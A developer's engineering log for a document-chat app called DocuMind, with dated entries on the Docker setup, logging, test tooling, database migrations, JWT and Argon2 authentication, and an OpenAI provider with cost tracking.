# DocuMind — Engineering Notes

Learning log for DocuMind. One entry is appended to the [Log](#log) after every
completed step. Old entries are never rewritten. The full brief is in `PLAN.md`,
the working rules are in `CLAUDE.md`.

## Table of contents

- [Progress](#progress)
  - [Phase 0 — Scaffold](#phase-0--scaffold)
  - [Phase 1 — Database + auth](#phase-1--database--auth)
  - [Phase 2 — LLM layer](#phase-2--llm-layer)
  - [Phase 3 — Ingestion + RAG](#phase-3--ingestion--rag)
  - [Phase 4 — Evals](#phase-4--evals)
  - [Phase 5 — Frontend](#phase-5--frontend)
  - [Phase 6 — Multimodal](#phase-6--multimodal)
  - [Phase 7 — Fine-tuning](#phase-7--fine-tuning)
  - [Phase 8 — Agent](#phase-8--agent)
  - [Phase 9 — Production hardening](#phase-9--production-hardening)
  - [Phase 10 — Ship](#phase-10--ship)
  - [Phase 11 — Docs + demo](#phase-11--docs--demo)
- [Log](#log)

## Progress

### Phase 0 — Scaffold

- [x] 0.1 Monorepo structure + Makefile
- [x] 0.2 docker-compose: postgres, redis, api, worker, frontend
- [x] 0.3 Core: config, JSON logging, exception handlers, health check
- [x] 0.4 Tooling: pre-commit, .env.example, pytest coverage, test DB fixture

### Phase 1 — Database + auth

- [x] 1.1 SQLAlchemy async models + Alembic migrations
- [x] 1.2 Register, login, JWT, argon2, roles

### Phase 2 — LLM layer

- [x] 2.1 LLMProvider protocol + OpenAIProvider (retries, cost, tracing)
- [x] 2.2 Versioned prompt registry + daily cost guard

### Phase 3 — Ingestion + RAG

- [x] 3.1 Upload API + storage interface
- [x] 3.2 arq ingestion job: PDF to chunks to embeddings to ChromaDB
- [x] 3.3 Retrieval + cited, streaming chat

### Phase 4 — Evals

- [x] 4.1 20 Q&A evaluation set
- [x] 4.2 Eval runner, baseline and one experiment

### Phase 5 — Frontend

- [x] 5.1 Auth pages, protected routes, API client
- [x] 5.2 App layout, uploads, streaming chat, source cards

### Phase 6 — Multimodal

- [x] 6.1 Image understanding and indexing
- [x] 6.2 Video transcription, frames and timestamp citations

### Phase 7 — Fine-tuning

- [x] 7.1 Dataset generation
- [x] 7.2 Colab training notebook (a finished experiment, not a model for production: see 2026-12-18)
- [x] 7.3 LocalProvider, model toggle and comparison evals (the provider and a developer-only selector are done; the eval comparison is incomplete and the gate is not passed: see 2026-12-18, step B)

### Phase 8 — Agent

- [x] 8.1 Function-calling agent loop with tools

### Phase 9 — Production hardening

- [ ] 9.1 Rate limits, cache, security headers, CORS, MIME sniffing, pagination
- [ ] 9.2 Admin page
- [ ] 9.3 Backend services coverage >= 80%

### Phase 10 — Ship

- [ ] 10.1 Production Dockerfiles + compose
- [ ] 10.2 GitHub Actions CI
- [ ] 10.3 Deploy on Render

### Phase 11 — Docs + demo

- [ ] 11.1 README
- [ ] 11.2 Architecture, API and runbook docs

## Log

<!-- Append new entries below, using the template in CLAUDE.md. -->

## 2026-12-12 — Phase 0.1: Monorepo structure + Makefile

**Built:** One repository holding a FastAPI backend and a React frontend. Both
start with `make dev`, and both have linting, strict type checks and tests.
There is no business logic yet.

**Files:**
- Root: `Makefile`, `.gitattributes`, `.gitignore` (changed), `NOTES.md` (changed)
- Backend: `backend/pyproject.toml`, `uv.lock`, `.python-version`, `README.md`,
  `src/app/main.py`, `src/app/py.typed`, `tests/test_main.py`, and an
  `__init__.py` in `app/` and in each layer: `api`, `services`, `repositories`,
  `models`, `schemas`, `core`, `llm`
- Frontend: `package.json`, `package-lock.json`, `vite.config.ts`,
  `eslint.config.js`, `tsconfig*.json`, `index.html`, `.gitignore`, `README.md`,
  `public/favicon.svg`, `src/main.tsx`, `src/App.tsx`, `src/App.test.tsx`,
  `src/index.css`, `src/test/setup.ts`
- Placeholders: `evals/README.md`, `finetune/README.md`, `docs/README.md`,
  `.github/.gitkeep`

**How it works:** `make dev` starts two servers. Uvicorn imports `app` from
`app/main.py` and serves the API on port 8000. Vite serves the React page on port
5173. Both reload when a file is saved. `create_app()` builds the API object, and
the tests call that same function to get their own copy of the app.

**Key concepts:**
- **App factory:** a function that builds the app. Each test gets a fresh app, so
  a change made in one test cannot leak into another.
- **ASGI:** the standard interface between an async Python web app and its server.
  FastAPI is the app, Uvicorn is the server. Because the interface is standard,
  tests can call the app in memory through `ASGITransport`, with no network port.
- **src layout:** code lives in `backend/src/app`, so Python can only import it
  once it is installed as a package. uv installs it in editable mode, so edits
  still apply at once.
- **Lockfiles:** `pyproject.toml` and `package.json` say which versions are
  allowed. `uv.lock` and `package-lock.json` record the exact versions installed,
  so every machine gets the same ones.
- **Static checks:** ruff finds style problems and likely bugs, and mypy checks
  types. Both work without running the code.

**Decisions:**
- **src layout**, not a flat `backend/app/`. With a flat layout, imports can work
  only because of the current folder, then fail inside Docker.
- **React 18 and ESLint**, not the React 19 and oxlint that the current Vite
  template generates, because our agreed stack names them.
- **TypeScript 6.0**, not 7.0, because typescript-eslint supports versions below
  6.1 only.
- **jsdom 29**, not 31, because versions 30 and up need Node 24.15 or later and
  this machine has 24.14.1.
- **Dependencies added only when a step needs them**, not all at once, so each one
  has a clear reason to be there.

**Commands:** from the repository root:
- `make install` installs everything from the lockfiles.
- `make dev` starts both servers. Ctrl+C stops them.
- `make lint` runs ruff, mypy, ESLint and the frontend build.
- `make test` runs pytest and Vitest.
- `make up` and `make down` need Phase 0.2. `make migrate` needs Phase 1.1.

**Interview Q&A:**
1. *Why use an app factory instead of one global app?* It gives each test an
   isolated app and lets configuration be passed in when the app is built. The
   module still exposes one `app` object, because Uvicorn needs something to import.
2. *Why a src layout?* It makes tests run against the installed package rather than
   whatever is in the current folder, so packaging mistakes show up early.
3. *Why split the backend into api, services, repositories and models?* Each layer
   has one job. Routes handle HTTP, services hold business rules, repositories run
   queries. I can test business rules without HTTP and change the database code
   without touching routes.

**Gotchas:**
- uv warns that `VIRTUAL_ENV` does not match when the old root `.venv` is active.
  It is harmless, because uv uses `backend/.venv` anyway. Run `deactivate` to
  remove the warning.
- uv may warn that it failed to hardlink files because its cache and the project
  can be on different drives. It copies the files instead, which is only slower.
- pytest-asyncio warned about an unset fixture loop scope. Fixed by setting
  `asyncio_default_fixture_loop_scope = "function"` in `pyproject.toml`.
- The API did not respond in the first scripted `make dev` test. The log folder for
  that test did not exist, so there were no logs and the cause is unconfirmed. After
  creating the folder, the next four `make dev` runs all worked.

## 2026-12-13 — Phase 0.2: Docker Compose stack

**Built:** One command, `make up`, starts five containers: PostgreSQL, Redis, the
API, a background worker and the frontend. A test job called `ping` proves that
work can be handed from one process to another through Redis. `make watch` copies
code edits into the running containers.

**Files:**
- Root: `docker-compose.yml`, `Makefile` (changed), `.env.example` (changed)
- Backend: `Dockerfile`, `.dockerignore`, `src/app/core/config.py`,
  `src/app/worker.py`, `pyproject.toml` and `uv.lock` (changed: arq,
  pydantic-settings), `tests/conftest.py`, `tests/test_config.py`,
  `tests/test_worker.py`, `tests/integration/test_worker_queue.py`
- Frontend: `Dockerfile`, `.dockerignore`

**How it works:** Each Dockerfile is a recipe for an image. Compose starts
containers from those images on one private network, where each service name works
as an address, such as `redis:6379`. Postgres and Redis start first. The API waits
until both are healthy, and the worker waits for Redis. For a job, the caller
writes the job to Redis, the worker picks it up, runs the function and writes the
result back to Redis, where the caller reads it.

**Key concepts:**
- **Image and container:** an image is a read-only template. A container is a
  running copy of it and can be thrown away.
- **Layer cache:** each Dockerfile step is saved. We copy the lockfile and install
  packages before copying our code, so a code edit does not reinstall packages.
- **Health check:** a command Docker repeats to ask "does this service work?". A
  process can be running and still be unable to answer.
- **Named volume:** storage that lives outside the container. `make down` deletes
  containers but keeps volumes. `docker compose down --volumes` deletes the data.
- **Job queue (Redis + arq):** slow work, such as indexing a PDF, is put in a queue
  so the API can answer at once. A separate worker process does the work.
- **Compose Watch:** `sync` copies a changed file, `sync+restart` also restarts the
  container, and `rebuild` builds a new image when a lockfile changes.
- **Port mapping:** `127.0.0.1:5433:5432` means port 5433 on this machine leads to
  port 5432 in the container, and only this machine can connect.
- **Typed settings:** `Settings` reads environment variables once and stops the app
  with a clear error if one is missing or invalid.

**Decisions:**
- **arq**, not Celery, because arq is built for async Python like our API.
- **Compose Watch**, not bind mounts. File change events from a Windows folder are
  unreliable inside Linux containers, and a mount would hide the image's packages.
- **Port 5433**, not 5432, because a PostgreSQL 18 service on this machine uses 5432.
- **Own volumes** (`documind_postgres_data`, `documind_redis_data`), not a shared
  database, so this project cannot damage another project's data.
- **Integration tests run only on request**, so `make test` works without Docker.
- **`127.0.0.1`**, not a longer arq timeout, for the `localhost` problem below. A
  longer timeout would still lose 2 seconds on each connection.

**Commands:**
- `make up` builds and starts everything, and waits until it is healthy.
- `docker compose ps` shows the state. `docker compose logs -f worker` follows a log.
- `make test-integration` sends a real `ping` job. It needs the stack running.
- `make watch` starts the stack with live code updates. Ctrl+C stops it.
- `make infra` starts only Postgres and Redis, for use with `make dev`.
- `make down` stops everything and keeps the data.

**Verified:**
- All five containers became healthy.
- `ping` returned `pong`. With the worker stopped, the job waited in Redis and ran
  18.65 s later when the worker came back.
- Watch: an API edit was live in about 3 s, the worker restarted and ran the edited
  job, and the frontend updated through Vite. Not tested: the `rebuild` rules.
- A Postgres row and a Redis key survived `make down` and `make up`.
- The existing PostgreSQL service, the `aichatbot-postgres` container and the
  details of the `insightvault-ai_pgdata` volume were the same before and after.

**Interview Q&A:**
1. *Why a separate worker instead of doing the work in the API?* Slow work would
   keep the user waiting and use up the API's capacity. With a queue the API answers
   at once, jobs wait if the worker is down, and workers can be scaled separately.
2. *What does `depends_on` with `service_healthy` add?* Plain `depends_on` only waits
   for the container to start. A database needs more time before it accepts
   connections, so we wait for its health check to pass.
3. *What happens to the data when a container is deleted?* Anything inside the
   container is lost. Data in a named volume stays, and a new container can use it.

**Gotchas:**
- **Damaged images after the Docker storage problem.** `docker images` listed all six,
  but two had damaged files. In `node:24-slim`, `npm ci` failed with
  `ERR_INVALID_PACKAGE_CONFIG`. In the `uv` image, the `uv` program was 0 bytes.
  Linux ran the empty file as an empty script and reported success, so the build
  passed and the containers failed later with code 127, "command not found".
- **Pulling again did not repair the Node image**, most likely because the build cache
  still held the damaged layers. We removed the image and today's cache entries by
  ID, then pulled again. `docker builder prune` would also have cleared the cache of
  another project.
- **`localhost` timed out on Windows.** It tries IPv6 (`::1`) first, and Windows takes
  about 2 s to give up, but arq waits 1 s per attempt. Use `127.0.0.1` in `.env` too.

## 2026-12-13 — Phase 0.3: Core (settings, JSON logs, errors, health)

**Built:** Every log line from our code and from the API and worker libraries is now
JSON. Each request gets an ID that appears in its logs, its response header and any
error. All errors have the same shape. `/api/v1/health` reports whether PostgreSQL
and Redis really answer.

**Files:**
- New in `backend/src/app/`: `core/logging.py`, `core/middleware.py`,
  `core/exceptions.py`, `core/database.py`, `core/redis.py`, `schemas/error.py`,
  `schemas/health.py`, `repositories/health.py`, `services/health.py`,
  `api/dependencies.py`, `api/v1/__init__.py`, `api/v1/router.py`, `api/v1/health.py`
- New tests: `tests/test_logging.py`, `tests/test_errors.py`, `tests/test_health.py`,
  `tests/integration/test_health_endpoint.py`
- Changed: `core/config.py`, `main.py`, `worker.py`, `tests/conftest.py`,
  `tests/test_config.py`, `tests/test_worker.py`, `pyproject.toml`, `uv.lock` (added
  structlog, SQLAlchemy, asyncpg; redis is now listed directly), `docker-compose.yml`,
  `.env.example`

**How it works:** `RequestContextMiddleware` wraps every request. It creates a
`request_id`, stores it for the length of the request, and at the end adds it to the
response and writes one `request_finished` line. The health route asks
`HealthService`, which asks `HealthRepository` to run `SELECT 1` and `PING` at the
same time, with a limit of 2 s each. The answer is 200 if both work, otherwise 503.

**Key concepts:**
- **Structured logging:** a log line is a set of named fields, not a sentence, so
  tools can search it, for example for every line with `status` 500.
- **Context variables:** storage that belongs to one async task. Like `MDC` in Java,
  but a thread-local would not work here, because one thread serves many requests.
- **ASGI middleware:** code around every request, like a servlet `Filter`.
- **Exception handlers:** one place that turns errors into responses, like
  `@RestControllerAdvice`. Services raise an `AppError` and know nothing about HTTP
  responses.
- **Dependency injection:** the route asks for a `HealthService` and FastAPI builds
  it. Tests swap in a fake one.
- **Connection pool:** opening a database connection is slow, so the engine keeps
  some open and reuses them, like HikariCP.
- **Lifespan:** code that runs at startup and shutdown, like `@PostConstruct` and
  `@PreDestroy`.

**Decisions:**
- **structlog**, not a hand-written JSON formatter, because fields and request context
  are built in.
- **Plain ASGI middleware**, not `BaseHTTPMiddleware`, which has known problems with
  context variables and adds overhead to streaming.
- **Crashes are caught in our middleware**, not with `exception_handler(Exception)`.
  Starlette runs that handler outside our middleware, so the 500 would have no ID
  header and the crash would be logged twice.
- **The 503 from health keeps the health report**, not the standard error shape,
  because the point is to show which part failed. It is the only exception.
- **The API starts even if a data store is down**, so health can report it and the API
  recovers by itself.
- **Nothing secret in output:** validation errors leave out the value, request logs
  leave out the query string, tracebacks leave out local variables, and settings
  errors leave out the address.

**Commands:**
- `curl.exe -i http://127.0.0.1:8000/api/v1/health` shows the report.
- `docker compose logs api | Select-String "<request_id>"` finds one request.
- `LOG_LEVEL=DEBUG` in `.env` shows more detail.

**Verified:**
- 43 unit tests and 2 integration tests pass.
- With Redis stopped, and then with PostgreSQL stopped, health answered 503 in 2.0 s
  and named the right part. After each restart it answered 200, without an API restart.
- Docker marked the API `unhealthy` 48 s after Redis stopped.
- Compose Watch `rebuild`, left open in 0.2: adding the Python packages changed
  `uv.lock`, and Watch rebuilt both backend images and replaced both containers in
  about 115 s. The frontend `package-lock.json` rule is still untested.

**Interview Q&A:**
1. *How do you trace one request through the logs?* Middleware gives it an ID and
   stores it in a context variable. The logger adds it to every line, and the user sees
   it in the error, so a support message leads straight to the right lines.
2. *Why does the health check test the database and Redis?* A process can run and
   still be useless. A check of the dependencies shows if it can do its work. The risk
   is that a platform restarts a healthy API because the database is down, so large
   systems use two checks: liveness (is it running?) and readiness (can it work?).
3. *What does the user see when the code crashes?* A general message and a request ID.
   The traceback goes only to the logs, because it can reveal how the system works.

**Gotchas:**
- **The worker crashed when Redis stopped and stayed down.** arq exits when it loses
  Redis. This was already so in 0.2, and the outage test exposed it. Fixed with
  `restart: on-failure` in Compose.
- **arq replaces the logging setup** after it imports our file. `--custom-log-dict`
  makes it use our JSON setup.
- **Two test files were both named `test_health.py`**, which mypy and pytest refused.
  The integration test is now `test_health_endpoint.py`.
- **Some lines are still plain text:** three lines from Uvicorn's `--reload` parent
  process, and the traceback when the worker process itself dies.
- **A stopped container causes a timeout, not "connection refused"**, so the logged
  reason was `TimeoutError()`.

**Final check (added after a second full run):** all the tests and both outage tests
passed again. A crash was also tried on a real Uvicorn server, with a temporary route
outside the project: the user got a 500 with the request ID and no internal details,
and the traceback was logged exactly once, as JSON.

## 2026-12-13 — Phase 0.4: Tooling (Git hooks, coverage, test database)

**Built:** Every `git commit` now runs quick checks and stops if one fails. The tests
report how much code they ran and fail below 80%. Tests that need a database get their
own one, and everything they write is undone.

**Files:**
- New: `.pre-commit-config.yaml`, `backend/tests/integration/conftest.py`,
  `backend/tests/integration/test_database.py`, `backend/tests/test_database_guard.py`,
  and an empty `__init__.py` in `backend/tests/` and `backend/tests/integration/`
- Changed: `Makefile`, `backend/pyproject.toml`, `backend/uv.lock` (added pre-commit),
  `.env.example`, `tests/test_config.py`, `tests/integration/test_worker_queue.py`, and
  the import lines of the other tests that use `conftest.py`

**How it works:** `make hooks` puts a small script in `.git/hooks`. Git runs it before
each commit, and it runs the checks that match the changed files. For database tests,
the `db_session` fixture opens a transaction, gives the session to the test, and rolls
the transaction back at the end.

**Key concepts:**
- **Git hook:** a script Git runs at a certain moment. It is not stored in the
  repository, so everyone who clones the project runs `make hooks` or `make install`.
- **Line and branch coverage:** which lines ran, and whether both outcomes of each `if`
  were tried, like JaCoCo. It shows what is untested, not whether the tests are good.
- **Fixture:** setup code that pytest passes to a test by name. Code after `yield` is
  the clean-up.
- **Transaction rollback:** undoes all changes since the transaction began. In
  PostgreSQL this includes CREATE TABLE. Like `@Transactional` on a Spring test.
- **Savepoint:** a bookmark inside a transaction. The code under test may call
  `commit()`, but it only sets a savepoint, so the outer rollback still undoes it.

**Decisions:**
- **Hooks run our own ruff, mypy and ESLint**, not copies managed by pre-commit, so a
  hook and `make lint` always use the same version.
- **Real PostgreSQL**, not SQLite, because SQLite behaves differently and could hide
  errors.
- **A second database in our container**, not Testcontainers, so there is no new
  dependency.
- **The name must end in `_test`**, or the fixture refuses to run. The application's
  settings do not know this database at all.
- **No tests in the hook**, because slow hooks get skipped. CI will run them.
- **Tests are packages now**, because two `conftest.py` files would clash like the two
  `test_health.py` files did in 0.3.

**Commands:**
- `make hooks` installs the Git hook.
- `uv --directory backend run pre-commit run --all-files` runs every hook by hand.
- `make test` runs the tests that need no Docker, with coverage.
- `make up`, then `make test-all`, runs everything. This shows the full coverage.
- `TEST_DATABASE_URL` points the database tests to another server if needed.

**Verified:**
- 51 unit and 6 integration tests pass. Coverage is 96% for `make test` and 99% for
  `make test-all`. An impossible limit of 99.9% made the run fail, as it should.
- In a throwaway copy, the hook blocked: bad formatting, an unused import, an undefined
  name, a type error, an ESLint error, a fake API key, `.env`, `.env.local`, a private
  key, a 2 MB file and broken YAML. Good commits passed in 2 to 3 seconds.
- **Isolation:** a dump of the development database, the details of the
  `insightvault-ai_pgdata` volume, the old container and the Windows PostgreSQL service
  were the same before and after. `documind_test` had no tables left.
- **Phase 0 as a whole:** `make lint`, `test`, `up`, `down` and `dev` work, and health
  answers 200 both in Docker and with `make dev`. `make migrate` fails until Phase 1.1
  adds Alembic. `make install` was not run in full, only its three steps separately in
  the throwaway copy.

**Interview Q&A:**
1. *How do your tests stay independent of each other?* Each database test runs in a
   transaction that is rolled back, even if the code commits or crashes. The order of
   the tests does not matter.
2. *Is 80% coverage enough?* It is a floor, not a goal. It catches new code without any
   tests. Coverage only shows that lines ran, so the checks in the tests matter more.
3. *Can a developer skip the hooks?* Yes, with `git commit --no-verify`. Hooks give fast
   feedback, but only CI on the server can enforce the rules.

**Gotchas:**
- **The hook stores the path of `backend/.venv`.** After moving the project or deleting
  that folder, run `make install` or `make hooks` again.
- **When ruff fixes a file, the commit still stops.** Run `git add` and commit again.
- **The key check finds keys that start with `sk-`** (OpenAI, Langfuse). It does not know
  every kind of secret.
- **The greenlet setting for coverage made no difference yet:** the result was the same
  without it. It is kept for the larger database code from Phase 1 on.

## 2026-12-13 — Phase 1.1: Database models and migrations

**Built:** Six tables, described as Python classes and created by a versioned migration:
users, documents, chunks, chat sessions, messages and usage logs. The database itself
refuses invalid data. There is no register or login yet; that is Phase 1.2.

**Files:**
- New in `backend/src/app/models/`: `base.py`, `user.py`, `document.py`, `chat.py`,
  `usage.py`
- New migration setup: `backend/alembic.ini`, `backend/migrations/env.py`,
  `backend/migrations/script.py.mako`, and the first migration in
  `backend/migrations/versions/`
- New tests: `tests/test_models_metadata.py`, `tests/integration/test_migrations.py`,
  `tests/integration/test_models.py`
- New document: `docs/data-lifecycle.md`
- Changed: `models/__init__.py`, `tests/integration/conftest.py`,
  `tests/integration/test_database.py`, `tests/test_database_guard.py`, `Makefile`,
  `docker-compose.yml`, `pyproject.toml`, `uv.lock` (added Alembic), `docs/README.md`

**How it works:** The models say what the tables should look like. `make migration`
compares them with the database and drafts a Python file with the changes. After I have
read it, `make migrate` applies it. Alembic keeps the last applied version in the table
`alembic_version`, so each migration runs only once.

**Key concepts:**
- **ORM model:** a class that stands for a table, like a JPA `@Entity`.
- **Migration:** one versioned step that changes the database, like a Flyway script.
  `upgrade` applies it and `downgrade` undoes it.
- **Constraint:** a rule the database checks on every write, even if our code has a bug.
- **Cascade:** what happens to the rows that point to a deleted row. `CASCADE` deletes
  them too, `SET NULL` keeps them without the link.
- **Index:** a sorted lookup, like the index of a book. PostgreSQL does not create one
  for foreign keys by itself.
- **Schema drift:** models and database no longer match, usually because someone changed
  a model and forgot the migration.

**Decisions:**
- **Migrations run only with `make migrate`**, not when the API starts, because several
  API copies would all try it at once.
- **UUIDs**, not 1, 2, 3, because they cannot be guessed and are known before saving.
- **Text with a CHECK rule**, not a PostgreSQL ENUM, which is awkward to change later.
- **Deleting a user deletes their documents and chats. Usage rows stay without a name.**
- **Chunk text is only in ChromaDB**, so there is one copy. If ChromaDB is lost, the
  documents must be processed again.
- **Messages are sorted by `sequence`**, not `created_at`, because rows saved in one
  transaction have the same time. A test with 50 messages shows it.
- **No `relationship()` between models yet.** In async code, loading related rows by
  accident causes errors. Queries will ask for what they need.

**Clean-up that is still needed:** deleting a row does not delete its ChromaDB vectors or
its uploaded file. `docs/data-lifecycle.md` has the rules and what Phases 3, 6 and 9 must
add. PLAN.md has no phase for deleting documents or users yet.

**Commands:**
- `make migrate` applies all new migrations.
- `make migration name=add_something` drafts one. Always read it before applying it.
- `docker compose exec postgres psql -U documind -d documind -c "\dt"` lists the tables.
- `make up`, then `make test-all`, runs everything.

**Verified:**
- 60 unit and 38 integration tests pass. Coverage is 97% for `make test` and 99% for
  `make test-all`.
- Upgrade, downgrade to empty and upgrade again work, in a test and on the command line
  with `documind_test`.
- Models and migration match exactly. To test the test, four changes were made to the
  models on purpose, and each one was found. Alembic's own comparison missed two of them:
  a changed CHECK rule and a new enum value.
- **Safety:** only `documind_test` on `127.0.0.1:5433` can be dropped, and only if the
  server reports the name `documind-docker`. Before the container had that name, the
  tests refused to run. A marker row in the development database survived a full test
  run. The other PostgreSQL service, container and volume did not change.

**Interview Q&A:**
1. *Why not let the ORM create the tables?* That works only for an empty database. Real
   ones hold data and must change step by step, in the same order everywhere, with a
   history in Git.
2. *Why check rules in the database as well as in the code?* Code has bugs, and two
   requests can run at the same moment. If both check that an email is free, both can
   pass. Only the database's unique rule can stop the second one.
3. *What happens when a user is deleted?* Their documents, chunks and chats are deleted
   by cascade. Usage rows stay without a name for correct totals. Vectors and files are
   outside PostgreSQL, so a job must delete them before the row is removed.

**Gotchas:**
- **`make migration` also creates the empty table `alembic_version`** in the database it
  compares with. I expected it only to read.
- **Alembic's comparison does not see every change.** It missed changed CHECK rules, so
  our own stricter test compares those too.
- **`make test-integration` now needs the server name from `docker-compose.yml`.** If it
  says `Expected server "documind-docker"`, run `make up` once.
- **Saving related rows needs a `flush()` in between.** Without `relationship()`,
  SQLAlchemy does not know that the user must be saved before the document.

## 2026-12-13 — Phase 1.2: Registration, login and roles

**Built:** People can register, log in and make requests as themselves. Passwords are
stored as Argon2id hashes. Login returns a short access token and a longer refresh token.
Routes can ask for the current user or for an admin.

**Files:**
- New in `backend/src/app/`: `core/security.py`, `schemas/auth.py`, `schemas/user.py`,
  `repositories/user.py`, `services/auth.py`, `api/v1/auth.py`
- New tests: `tests/test_security.py`, `tests/test_auth_service.py`,
  `tests/test_auth_routes.py`, `tests/test_database.py`, `tests/integration/test_auth.py`
- Changed: `api/dependencies.py`, `api/v1/router.py`, `core/config.py`,
  `core/database.py`, `core/exceptions.py`, `main.py`, `tests/conftest.py`,
  `tests/test_config.py`, `tests/integration/conftest.py`, `docker-compose.yml`,
  `.env.example`, `pyproject.toml`, `uv.lock` (added argon2-cffi, pyjwt,
  email-validator)

**How it works:** At login the service finds the user, checks the password against the
stored hash and signs two tokens. The client sends the access token with every request.
`get_current_user` checks its signature, expiry and type, then loads the user from the
database, so a deactivated account stops working at once. `require_admin` also checks the
role. When the access token expires, the client trades the refresh token for a new one.

**Key concepts:**
- **Password hashing:** a one-way calculation. At login we hash again and compare. Argon2
  is slow and needs much memory on purpose, which makes guessing expensive.
- **Salt:** random data in each hash, so equal passwords get different hashes.
- **JWT:** a signed note with the user's ID and an expiry time. Anyone can read it, but
  only the server can sign it. So it must not contain secrets.
- **Access and refresh token:** the access token travels with every request, so it lives
  only 15 minutes. The refresh token is used rarely and lives 7 days.
- **401 and 403:** 401 means "I do not know who you are", 403 means "I know, but you may
  not do this".
- **Timing attack:** learning something from how long an answer takes.

**Decisions:**
- **The role is read from the database, not stored in the token**, so a change takes
  effect at once.
- **Refreshing gives no new refresh token**, otherwise a stolen one could be renewed
  forever. The user logs in again after 7 days.
- **JSON login**, not FastAPI's form login, so every request is a Pydantic schema.
- **The service commits**, not a step after the request, so we never answer "created"
  for something that was not saved.
- **19 MiB for Argon2**, the OWASP minimum, not the library's 64 MiB, because several
  logins at once could fill a small server.
- **Hashing runs in a separate thread**, so it does not freeze other requests.

**Known limits, accepted in the plan:**
- No limit on login attempts until Phase 9.1. The app must not be public before that.
- No logout on the server. A stolen refresh token works for up to 7 days, unless the
  account is deactivated.
- Registration shows that an email is taken. There is no email verification and no
  password reset.
- The first admin is set by hand, after registering normally:
  `docker compose exec postgres psql -U documind -d documind -c "UPDATE users SET role='admin' WHERE email='you@example.com'"`

**Commands:**
- `http://127.0.0.1:8000/api/v1/docs` lets me try the routes. Paste the access token into
  "Authorize".
- `make test-all` runs everything. It needs `make up` first.
- `JWT_SECRET` in `.env` is required. `.env.example` shows how to create one. Changing it
  logs everyone out.

**Verified:**
- 110 unit and 48 integration tests pass. Coverage is 95% for `make test` and 99% for
  `make test-all`.
- 14 protections were removed on purpose, one at a time. A test failed each time.
- On the real stack, a failed login took the same time for a known and an unknown email:
  medians of 25.7 ms and 25.6 ms over 30 tries each.
- Health answered in about 0.1 s while 20 logins were running.
- After registering and logging in, the API log held no email, password, hash or token.
- Five registrations with one email at the same moment created one account.
- **Phase 1 as a whole:** the tables from 1.1 needed no change, and models and migration
  still match. Registration and login work in Docker and with `make dev`. The development
  database and the other PostgreSQL data were the same before and after.

**Interview Q&A:**
1. *Why Argon2 and not SHA-256?* SHA-256 is built to be fast, so an attacker can try
   billions of passwords per second. Argon2 is slow and needs memory for every try, which
   also makes graphics cards much less useful.
2. *What is the weak point of JWTs?* A signed token is valid until it expires, so it
   cannot simply be taken back. We keep access tokens short and load the user on every
   request, so deactivating an account works at once. Ending a single stolen refresh token
   would need a table of tokens.
3. *How do you avoid revealing who has an account?* Login gives one answer for every
   failure, and hashes a password even if the user does not exist, so the time is similar.

**Gotchas:**
- **A password with half of a Unicode character caused a 500.** JSON can contain
  `"\ud800"`, which cannot be encoded. It is now refused with a 422.
- **My first test for that was wrong.** It sent no JSON content type, so it failed for
  another reason. A test must fail for the right reason before the fix.
- **SQLAlchemy errors quote the values of the failed statement**, which could put a
  password hash into the logs. `hide_parameters=True` turns that off.
- **The test session must be set up like the real one.** Without
  `expire_on_commit=False` the tests failed with `MissingGreenlet`, but the app did not.
- **Some addresses are refused even if they look right**, for example those ending in
  `.test`, because they can never exist. Use `example.com` for tries.

## 2026-12-16 — Phase 2.1: LLM provider

**Built:** One safe way to ask an OpenAI model a question. Every call has a time limit,
retries, an exact cost, an optional Langfuse trace and a row in `usage_logs`. No route
uses it yet; chat comes in Phase 3.3.

**Files:**
- New in `backend/src/app/`: `llm/base.py`, `llm/openai_provider.py`, `llm/pricing.py`,
  `llm/tracing.py`, `repositories/usage.py`, `services/llm.py`
- New tests: `tests/llm_fakes.py`, `tests/test_llm_pricing.py`,
  `tests/test_openai_provider.py`, `tests/test_llm_service.py`,
  `tests/integration/test_llm_usage.py`
- Changed: `core/config.py`, `main.py`, `tests/conftest.py`, `tests/test_config.py`,
  `tests/test_main.py`, `docker-compose.yml`, `.env.example`, `pyproject.toml`, `uv.lock`
  (added openai, tenacity, langfuse), `CLAUDE.md`

**How it works:** Code calls `LLMService.complete()`. The service starts a trace and asks
the provider. The provider sends the request to OpenAI and tries again if the problem
looks temporary. The service then calculates the cost from the token counts, ends the
trace and saves the usage row. At the end it returns the answer.

**Key concepts:**
- **Token:** a piece of a word. Models read and write tokens, and we pay per token.
- **Provider interface (Protocol):** a list of methods that a class must have. The service
  only knows this list, so the local model in Phase 7 can take OpenAI's place.
- **Retry with random waiting:** wait a little longer each time, and by a random amount,
  so that many clients do not all come back at the same moment.
- **Reasoning tokens:** hidden "thinking" of newer models. We never see them, but we pay
  for them as output.
- **Prompt cache:** OpenAI remembers the start of a long prompt. Reading it again is
  cheaper, saving it costs a little more.
- **Trace:** the record of one call, with its tokens, cost and duration, on a website.

**Model change:** OpenAI shuts `gpt-4o-mini` down on 2027-01-14 and names `gpt-6-luna` as
the replacement. Checked on 2026-12-16 in OpenAI's documentation, in dollars per million
tokens:

| | gpt-6-luna | gpt-4o-mini |
|---|---|---|
| Input | 0.10 | 0.15 |
| Cached input | 0.01 | 0.075 |
| Saving to the cache | 0.125 | no extra charge |
| Output | 0.50 | 0.60 |

Luna works with the Chat Completions API and reads images, which Phase 6.1 needs. Above
272,000 input tokens the whole call costs more, and our calculation includes that.
`OPENAI_MODEL` selects the model.

**Decisions:**
- **Tracing, cost and usage rows are in the service, not in `OpenAIProvider`.** Otherwise
  the local model would need a copy of that code.
- **Only models with a known price are allowed.** A free choice of model could spend the
  budget without showing it. A new model needs its name in `config.py`, its price and its
  reasoning setting. A test fails if one is missing.
- **Luna's reasoning is turned off.** It is on by default, costs output tokens and could
  use up the output limit before any text appears. With Chat Completions, Luna can also
  call functions only when reasoning is off, which matters for Phase 8. Phase 4 can
  measure whether answers are good enough.
- **Chat Completions, not the newer Responses API**, because local model servers commonly
  support the same format.
- **The usage row has its own transaction.** The money is spent even if the request fails
  later. If saving fails, the user still gets the answer.
- **Langfuse gets no prompt or answer text** unless `LANGFUSE_CAPTURE_CONTENT=true`,
  because prompts will contain private documents.

**Known limits:**
- A failed call has no usage row, because OpenAI sends no token count. An attempt that
  timed out may still be billed, so our total can be slightly too low.
- Prices are in the code. If OpenAI changes them, `pricing.py` must be changed by hand.
- `gpt-4o-mini-transcribe`, planned for Phase 6.2, is shut down on 2027-02-26. OpenAI
  names `gpt-transcribe` as one replacement.
- `PLAN.md` still names `gpt-4o-mini`. `CLAUDE.md` now names `gpt-6-luna`.

**Commands:**
